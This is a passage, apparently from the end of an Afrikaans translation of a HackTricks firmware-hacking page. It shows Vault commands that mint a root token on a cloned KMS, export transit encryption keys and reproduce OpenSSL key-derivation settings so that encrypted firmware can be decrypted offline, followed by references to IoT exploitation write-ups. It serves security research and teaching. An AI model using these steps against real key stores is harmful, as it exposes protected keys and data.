NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Met worteltoegang op die gekloonde KMS:

- Maak transit-sleutels slegs binne die geïsoleerde kloon uitvoerbaar: `vault write transit/keys/<name>/config exportable=true`
- Voer die ontomhulsleutel uit: `vault read transit/export/encryption-key/<name>`
- Probeer die herwonne RSA-sleutel met die presiese opvulling/hash-paar wat deur die KMS gebruik word. ’n Mislukte PKCS#1 v1.5-dekripsie en ’n mislukte verstek-OAEP-dekripsie **bewys nie** dat die sleutel verkeerd is nie; baie Vault-gesteunde werkvloeie gebruik OAEP met SHA-256, terwyl algemene biblioteke SHA-1 as verstek gebruik.
- As die loonvrag met `Salted__` begin, herhaal die verskaffer se OpenSSL-KDF presies (`EVP_BytesToKey`, dikwels MD5 op ouer toestelle) voordat jy AES-CBC-dekripsie probeer.

Dit verander “geënkripteerde firmware” in ’n meer algemene probleem: **herwin die toestel se operasionele sleutels en herhaal dan die presiese ontomhul- en KDF-parameters vanlyn**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Opleiding en sertifisering

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Firmware kraak met Claude: Vaardigheid op seniorvlak, outonomie op juniorvlak](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Metodologie vir firmware-sekuriteitstoetsing](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Praktiese IoT-inbraak: Die definitiewe gids tot aanvalle op die Internet van Dinge](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Uitbuiting van nuldagkwesbaarhede in verlate hardeware – Trail of Bits-blog](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Hoe ’n slimtoestel van $20 my toegang tot jou huis gegee het](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Nou sien jy mi: Nou is jy gekap](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv – Uitbuiting van die Tesla Wall Connector via sy laaipoortverbinding – Deel 2: omseiling van die anti-afgraderingsbeskerming](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Laat dit flikker: Oor-die-lug-uitbuiting van die Philips Hue Bridge](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS op QEMU Deel 1: Uitpak](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Linux-kerneldokumentasie - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS op QEMU Deel 2: Ontfouting en regstelling](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Dell BIOS-wagwoorde: Swak XOR-enkripsie maak herstel vanaf SPI-flitsgeheue moontlik (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Dell BIOS-wagwoordherwinningsnutsgoed](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Herhaling van hardeware-inbraak Deel 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Hoe en waarom ons die Cypherock-hardewarebeursie gekraak het: die volledige verhaal](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [IoTPwnBench-leesmij](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench-inheemse toestelscenario's en loonvragte](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench-gekorrigeerde tweelinge en gids vir fermwarebou](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench-boukieserskrip](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Die My Arcade Contra Pocket Player kapwerk – Deel II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
